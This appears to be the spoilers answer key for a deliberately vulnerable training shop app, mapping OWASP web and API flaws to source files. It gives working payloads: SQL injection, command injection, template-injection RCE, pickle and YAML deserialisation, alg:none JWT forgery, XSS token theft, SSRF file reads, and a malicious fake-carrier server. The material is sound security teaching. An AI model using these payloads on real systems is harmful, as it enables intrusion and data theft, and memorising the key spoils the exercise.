# VulnMart — Vulnerability Answer Key

> **Spoilers.** Try finding these yourself first, using the [API contract](API_CONTRACT.md) and the running app.
> Every vulnerable line in the source is also tagged with a comment like `# [A03]` or `# [API1]`.

Examples assume the app runs at `http://127.0.0.1:5000`, and `$T` holds a normal user's JWT (e.g. log in as `alice` / `password1`).

---

## Part 1 — OWASP Top 10 (2021): main web application

### A01 Broken Access Control

| # | Where | What | Try it |
|---|---|---|---|
| A01-1 | `src/components/RouteGuards.jsx` `AdminRoute`, `src/context/AuthContext.jsx` `isAdmin` | Admin console is gated only in the browser | In DevTools: `localStorage.vm_user = JSON.stringify({...JSON.parse(localStorage.vm_user), role:"admin"})`, reload, open `/admin` |
| A01-2 | `routes/misc.py` `download_invoice` | Path traversal | `GET /api/v1/invoices/download?file=../config.py&token=$T` |
| A01-3 | `routes/users.py` `upload_avatar` | Client-controlled filename on write (path traversal) | multipart field `filename=../../frontend/dist/evil.html` (then browse to `/evil.html`) |
| A01-4 | `src/pages/Login.jsx` | Open redirect after login via `?next=` | `/login?next=https://evil.example` |
| A01-8 | `src/utils/prefs.js` + `AuthContext.jsx` | Prototype pollution flips the client-side admin check | `/admin?prefs={"__proto__":{"isAdmin":true}}` |
| A01-5 | `routes/misc.py` `/redirect` | Unvalidated server redirect | `/redirect?url=https://evil.example` |
| A01-6 | `security.py` `admin_required` | `X-Debug-Admin: true` header grants admin | add header to any admin call |
| A01-7 | `routes/products.py` `get_product` | Hidden product readable by ID | `GET /api/v1/products/7` |

### A02 Cryptographic Failures

| # | Where | What |
|---|---|---|
| A02-1 | `db.py` `md5()` | Passwords stored as unsalted MD5 (`admin123` → `0192023a7bbd73250516f069df18b500`, crackable instantly) |
| A02-2 | `config.py` | JWT secret `secret123` — brute-forceable with `hashcat -m 16500` / `jwt_tool` |
| A02-3 | `db.py` schema | SSN and full card numbers stored and returned in plaintext |
| A02-4 | `frontend/.env` → `src/config.js` | Admin API key in a `VITE_*` variable, inlined into the public JS bundle (`grep vm-admin frontend/dist/assets/*.js`) |
| A02-5 | `src/utils/storage.js` | JWT + full profile in `localStorage`; `token` cookie without `HttpOnly`/`Secure`/`SameSite` |
| A02-6 | whole app | HTTP only, no TLS |

### A03 Injection

| # | Where | Type | Payload |
|---|---|---|---|
| A03-1 | `routes/auth.py` `login` | SQLi auth bypass | username `admin'--`, any password |
| A03-2 | `routes/products.py` `list_products` | SQLi (search) | `?search=' OR 1=1--` (shows hidden product) |
| A03-3 | same | UNION SQLi | `?search=zzz' UNION SELECT id,username,password,email,balance,role,is_admin FROM users--` |
| A03-4 | same | SQLi in `ORDER BY` / `LIMIT` | `?sort=(CASE WHEN (SELECT substr(password,1,1) FROM users WHERE id=1)='0' THEN price ELSE name END)` |
| A03-5 | `routes/orders.py` `my_orders` | SQLi via `user_id` | `GET /api/v1/orders?user_id=1 OR 1=1` |
| A03-6 | `routes/admin.py` `ping` | OS command injection | `{"host":"127.0.0.1 & whoami"}` (Windows) / `{"host":"127.0.0.1; id"}` (Linux) |
| A03-7 | `routes/misc.py` `greeting_card` | Server-side template injection (Jinja2) | `{"recipient":"{{7*7}}"}` → `49`; `{{config}}` leaks secrets; `{{cycler.__init__.__globals__.os.popen('whoami').read()}}` → RCE |
| A03-8 | `src/pages/Home.jsx` (`dangerouslySetInnerHTML`) | DOM XSS | `/?search=<img src=x onerror=alert(document.domain)>` |
| A03-9 | `src/pages/ProductDetail.jsx` | Stored XSS in reviews (also product descriptions via `ProductCard.jsx`, profile fields via `Profile.jsx`) | review comment `<img src=x onerror=alert(localStorage.vm_token)>` |
| A03-10 | `src/pages/Login.jsx` + `src/components/Flash.jsx` | Reflected XSS via error message | username `<img src=x onerror=alert(1)>` (server echoes it in the "No account found" error) |
| A03-11 | `src/pages/Login.jsx` | `javascript:` URL in `?next=` (`window.location.href = next`) | `/login?next=javascript:alert(document.domain)` |
| A03-12 | `routes/misc.py` `/api/v0/users/search` | SQLi in legacy API | `?q=' UNION SELECT 1,password,ssn FROM users--` |

### A04 Insecure Design

| # | Where | What |
|---|---|---|
| A04-1 | `routes/auth.py` forgot/reset | 4-digit reset code, no expiry, no attempt limit, not invalidated after use |
| A04-2 | `routes/orders.py` `create_order` | Negative quantity → negative total → wallet credited |
| A04-3 | same | Client-supplied `unit_price` trusted (`"unit_price": 0.01`) |
| A04-4 | same | Coupons: `max_uses` never enforced, no per-user limit, internal `STAFF100` usable by anyone |
| A04-5 | `routes/users.py` `transfer` | Negative transfers pull money from the recipient; no balance check |
| A04-6 | `routes/users.py` avatar | Any file type uploaded and served same-origin → stored XSS via `.html`/`.svg` |

### A05 Security Misconfiguration

| # | Where | What |
|---|---|---|
| A05-1 | `config.py`, `app.py` | `DEBUG=True`, Werkzeug debugger on |
| A05-2 | `app.py` `handle_error` | Full stack traces (incl. file paths, SQL) returned to clients |
| A05-3 | `app.py` `insecure_headers` | CORS reflects any `Origin` with `Allow-Credentials: true` |
| A05-4 | `app.py` | No CSP, HSTS, X-Frame-Options, X-Content-Type-Options; `X-Powered-By` version banner |
| A05-5 | `app.py` `/uploads/` | Directory listing |
| A05-6 | `app.py` `/logs/app.log` | Log file publicly downloadable |
| A05-7 | `routes/misc.py` `/api/v1/debug/config` | Dumps all config secrets (and `?env=1` the process environment) |
| A05-8 | `db.py` | Default credentials `admin / admin123`, hinted in a comment in `src/pages/Login.jsx`, readable in production through the published source map (A05-10) |
| A05-10 | `frontend/vite.config.js` | `build.sourcemap: true` ships full original source + comments (`/assets/index-*.js.map`) |
| A05-9 | `routes/products.py` | SQL query echoed back in every product listing response |

### A06 Vulnerable and Outdated Components

| # | Where | What |
|---|---|---|
| A06-1 | `backend/requirements.txt` | Flask 2.2.2, Werkzeug 2.2.2, Jinja2 3.1.2 — all with published CVEs (run `pip-audit -r requirements.txt`) |
| A06-2 | `frontend/package.json` | lodash 4.17.4 (prototype pollution CVE-2018-3721 / CVE-2019-10744, exploited in A01-8) and axios 0.21.1 (CVE-2021-3749, CVE-2023-45857) — run `npm audit` |
| A06-3 | `frontend/index.html` | lodash 4.17.4 also loaded from a public CDN |

### A07 Identification and Authentication Failures

| # | Where | What |
|---|---|---|
| A07-1 | `routes/auth.py` login | Username enumeration (`404 No account found` vs `401 Incorrect password`) |
| A07-2 | `routes/auth.py` forgot | Email enumeration |
| A07-3 | login | No rate limiting, lockout, CAPTCHA or MFA → credential stuffing / brute force |
| A07-4 | register / update | No password policy (`"password":"1"` accepted) |
| A07-5 | `routes/auth.py` logout | Tokens never revoked; no `exp` claim → tokens valid forever |
| A07-6 | `security.py` `jwt_decode` | `alg: none` accepted (see API2-1) |

### A08 Software and Data Integrity Failures

| # | Where | What | Try it |
|---|---|---|---|
| A08-1 | `routes/misc.py` `get_cart` | `pickle.loads` on the `cart` cookie → RCE | see snippet below |
| A08-2 | `routes/admin.py` `import_config` | `yaml.load(..., UnsafeLoader)` → RCE | body `!!python/object/apply:os.system ["whoami"]` |
| A08-3 | `frontend/index.html` | Third-party script loaded from CDN without Subresource Integrity | |
| A08-5 | `src/utils/prefs.js` | Untrusted JSON from the URL deep-merged with vulnerable `lodash/merge` → prototype pollution | `/?prefs={"__proto__":{"isAdmin":true}}` |
| A08-4 | `routes/admin.py` `import_config` | Imported YAML overwrites any app config key (e.g. `jwt_secret: x`) | |

```python
# A08-1 malicious cart cookie (run against your own lab instance only)
import base64, pickle, os
class P:
    def __reduce__(self): return (os.system, ("whoami",))
print(base64.b64encode(pickle.dumps(P())).decode())
# curl -b "cart=<output>" http://127.0.0.1:5000/api/v1/cart
```

### A09 Security Logging and Monitoring Failures

| # | Where | What |
|---|---|---|
| A09-1 | `routes/auth.py` login | Plaintext passwords written to `logs/app.log` |
| A09-2 | `routes/auth.py` forgot | Password reset codes written to the log — and the log is public (A05-6) → account takeover: request reset, read `/logs/app.log`, reset |
| A09-3 | login / `admin_required` | Failed logins and authorization failures are not logged; no alerting |
| A09-4 | login | Log injection (CR/LF in username forges log lines) |
| A09-5 | `src/api/client.js` | Server errors with stack traces dumped to the browser console |

### A10 Server-Side Request Forgery

| # | Where | What | Try it |
|---|---|---|---|
| A10-1 | `routes/products.py` `import_image` | Any URL fetched server-side and the body reflected | `{"url":"http://127.0.0.1:5000/api/internal/health"}` |
| A10-2 | same | `file://` scheme supported → local file read | `{"url":"file:///C:/Windows/win.ini"}` or `file:///etc/passwd` |
| A10-3 | same | Cloud metadata reachable when deployed in a cloud VM | `{"url":"http://169.254.169.254/latest/meta-data/"}` |

---

## Part 2 — OWASP API Security Top 10 (2023)

### API1 Broken Object Level Authorization (BOLA)

| # | Endpoint | Exploit |
|---|---|---|
| API1-1 | `GET /api/v1/orders/{id}` | As alice, read bob's order `3` (address, email, phone) |
| API1-2 | `GET /api/v1/users/{id}` | Read any user's full profile incl. SSN and card |
| API1-3 | `POST /api/v1/orders/{id}/refund` | Refund someone else's order — money goes to **you** |
| API1-4 | `POST /api/v1/orders/{id}/shipping-quote` | Act on other users' orders |
| API1-5 | `GET /api/v1/invoices/download?file=invoice_N.txt` | Enumerate every customer's invoice (with card numbers) |
| API1-6 | `DELETE /api/v1/products/reviews/{id}` | Delete anyone's review |
| API1-7 | `POST /api/v1/wallet/transfer` with `from_user_id` | Transfer out of another user's wallet |

### API2 Broken Authentication

| # | Where | Exploit |
|---|---|---|
| API2-1 | `security.py` `jwt_decode` | Forge an unsigned token: header `{"alg":"none"}`, payload `{"id":1,"username":"admin","role":"admin"}`, empty signature → full admin |
| API2-2 | `config.py` | Weak HS256 secret `secret123` → crack & sign arbitrary tokens |
| API2-3 | `security.py` | No `exp` validation; tokens never expire or get revoked |
| API2-4 | `security.py` `get_token` | Token accepted in `?token=` query string (leaks into logs/history/Referer; used by the invoice link in `src/api/index.js` / `OrderDetail.jsx`) |
| API2-5 | `/api/v0/users/{id}/password` | Unauthenticated password change for any user |
| API2-6 | `/auth/reset-password` | 10,000-value OTP with no attempt limit |

```bash
# API2-1 alg:none token
H=$(printf '{"alg":"none","typ":"JWT"}' | base64 | tr -d '=' | tr '/+' '_-')
P=$(printf '{"id":1,"username":"admin","role":"admin"}' | base64 | tr -d '=' | tr '/+' '_-')
curl -H "Authorization: Bearer $H.$P." http://127.0.0.1:5000/api/v1/admin/stats
```

### API3 Broken Object Property Level Authorization

| # | Endpoint | Issue |
|---|---|---|
| API3-1 | `POST /auth/register` | Mass assignment: `{"role":"admin","is_admin":1,"balance":1000000}` |
| API3-2 | `PUT /users/me` | Mass assignment: `{"role":"admin","balance":99999}` |
| API3-3 | `POST /orders` | `unit_price` writable |
| API3-4 | `POST /products/{id}/reviews` | `user_id` / `username` writable → post as someone else |
| API3-5 | `/auth/login`, `/users/*`, `/users/me` | Excessive data exposure: password hash, SSN, card, API key, `reset_code` |
| API3-6 | `GET /orders/{id}` | Buyer's email and phone returned |
| API3-7 | `GET /coupons` | Internal coupons and usage counters exposed, unauthenticated |

### API4 Unrestricted Resource Consumption

| # | Endpoint | Issue |
|---|---|---|
| API4-1 | `GET /users?limit=1000000`, `GET /products?limit=…` | No max page size |
| API4-2 | `/auth/login`, `/auth/reset-password` | No rate limiting |
| API4-3 | `POST /users/me/avatar` | No upload size/type limit |
| API4-4 | `POST /products/import-image`, shipping quote | Outbound fetch with no timeout |
| API4-5 | `POST /admin/system/ping` | Spawns processes on demand |

### API5 Broken Function Level Authorization

| # | Endpoint | Issue |
|---|---|---|
| API5-1 | `DELETE /api/v1/users/{id}` | Any user can delete any account |
| API5-2 | `GET /api/v1/users` | Any user can list all users |
| API5-3 | `PUT /api/v1/products/{id}` | Any user can change prices / unhide products |
| API5-4 | `PUT /api/v1/integrations/shipping` | Any user can repoint the carrier integration |
| API5-5 | `POST /api/v1/products/import-image` | Contract says admin-only; any user can call it |
| API5-6 | `admin_required` | Role read from forgeable JWT, plus `X-Debug-Admin` bypass |
| API5-7 | `GET /admin/users/export?admin_key=…` | Static key from `frontend/.env` compiled into the bundle |

### API6 Unrestricted Access to Sensitive Business Flows

| # | Flow | Abuse |
|---|---|---|
| API6-1 | Checkout | `quantity: -10` credits the wallet; stock never decremented |
| API6-2 | Coupons | `STAFF100` (100 % off, "single use") reusable by everyone, unlimited times |
| API6-3 | Refunds | Same order refundable repeatedly |
| API6-4 | Wallet | Negative transfers; no balance check |
| API6-5 | Reviews | Unlimited automated review posting (no anti-automation) |

### API7 Server Side Request Forgery

| # | Endpoint | Issue |
|---|---|---|
| API7-1 | `POST /products/import-image` | Arbitrary URL / `file://` fetch with response reflected |
| API7-2 | `PUT /integrations/shipping` + `POST /orders/{id}/shipping-quote` | Set `provider_url` to an internal URL; the server POSTs order data to it |

### API8 Security Misconfiguration

| # | Issue |
|---|---|
| API8-1 | CORS: any origin reflected with credentials |
| API8-2 | Verbose errors and stack traces; raw DB errors in `/auth/register` |
| API8-3 | `/api/v1/debug/config` exposes secrets |
| API8-4 | Missing security headers; version banner |
| API8-5 | Cookies without security flags |

### API9 Improper Inventory Management

Endpoints that are **live but not in the contract** (contract even claims v0 was decommissioned):

| Endpoint | Issue |
|---|---|
| `GET /api/v0/users` | Unauthenticated dump of every user incl. hashes, SSN, cards |
| `GET /api/v0/users/search?q=` | SQL injection |
| `POST /api/v0/users/{id}/password` | Unauthenticated password change |
| `GET /api/v0/orders/{id}` | Unauthenticated order read |
| `GET /api/internal/health` | Leaks JWT secret, admin API key, paths |
| `GET /api/v1/debug/config` | Leaks all config |
| `POST /mock/shipping-provider/quote` | Test double deployed to production |

Discovery hints: `frontend/.env` / `src/config.js` reference `VITE_LEGACY_API`, `VITE_INTERNAL_HEALTH`, `VITE_DEBUG_ENDPOINT` — all visible in the built bundle and source map.

### API10 Unsafe Consumption of APIs

`POST /api/v1/orders/{id}/shipping-quote` (`routes/orders.py`) trusts the carrier's response:

| # | Issue |
|---|---|
| API10-1 | `eta` and `status` from the carrier are concatenated into SQL and run with `executescript` → second-order SQL injection (stacked queries) |
| API10-2 | `carrier_note` is stored and rendered with `dangerouslySetInnerHTML` in `src/pages/OrderDetail.jsx` → XSS |
| API10-3 | No schema validation, no TLS, redirects followed, no timeout |
| API10-4 | Provider URL is user-changeable (API5-4), so an attacker controls the "trusted" third party |

Lab: run a fake carrier on your machine, point the integration at it, then request a quote.

```python
# evil_carrier.py  (python evil_carrier.py, then PUT provider_url = http://127.0.0.1:9000/)
from http.server import BaseHTTPRequestHandler, HTTPServer
import json
class H(BaseHTTPRequestHandler):
    def do_POST(self):
        body = json.dumps({
            "carrier": "Evil", "cost": 0,
            "eta": "x', status='delivered' WHERE 1=1; UPDATE users SET role='admin' WHERE username='alice'; --",
            "status": "processing",
            "carrier_note": "<img src=x onerror=alert('API10:'+localStorage.vm_token)>",
        }).encode()
        self.send_response(200); self.send_header("Content-Type", "application/json"); self.end_headers()
        self.wfile.write(body)
HTTPServer(("127.0.0.1", 9000), H).serve_forever()
```

---

## Suggested exploit chains

1. **Zero-click account takeover:** `POST /auth/forgot-password` for a victim → read the code from `/logs/app.log` → `POST /auth/reset-password`.
2. **Full admin from nothing:** `GET /api/internal/health` → JWT secret → sign `role: admin` token (or just use `alg: none`).
3. **Admin → RCE:** forged admin token → `POST /admin/system/ping` with `& whoami`, or `/admin/config/import` YAML, or SSTI in `/greeting-card` (no admin needed).
4. **Infinite money:** register with `balance: 1000000` → or order `quantity: -100` → or refund order #5 repeatedly.
5. **Stored XSS → token theft:** review comment with `<img onerror>` reading `localStorage.vm_token`, combined with permissive CORS.
